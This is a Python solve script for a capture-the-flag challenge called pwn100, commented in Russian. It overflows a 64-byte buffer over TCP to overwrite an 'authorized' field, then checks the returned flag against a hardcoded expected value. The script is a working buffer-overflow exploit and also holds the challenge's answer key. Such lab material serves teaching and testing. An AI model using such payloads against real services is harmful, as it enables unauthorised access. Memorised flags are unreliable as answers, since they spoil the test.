#!/usr/bin/env python3
"""Решение pwn100: переполняем буфер на 64 байта и затираем поле authorized.
Шлём 64 байта заполнителя + 8 ненулевых байт — authorized становится != 0, программа печатает флаг.
Без сторонних библиотек: обычный TCP-сокет. Запуск: python3 solve/solve.py [host] [port]
"""
import re
import socket
import sys

EXPECTED = "urfu{stack_overflow_101}"


def solve(host, port):
    payload = b"A" * 64 + b"\x01" * 8      # 64 — размер buf, дальше идёт authorized
    with socket.create_connection((host, port), timeout=10) as s:
        s.sendall(payload)
        s.shutdown(socket.SHUT_WR)
        data = b""
        while True:
            chunk = s.recv(4096)
            if not chunk:
                break
            data += chunk
    m = re.search(rb"urfu\{[^}]+\}", data)
    if not m:
        raise SystemExit(f"флаг не получен, ответ: {data!r}")
    return m.group(0).decode()


if __name__ == "__main__":
    host = sys.argv[1] if len(sys.argv) > 1 else "localhost"
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 9101
    flag = solve(host, port)
    print(flag)
    sys.exit(0 if flag == EXPECTED else 1)
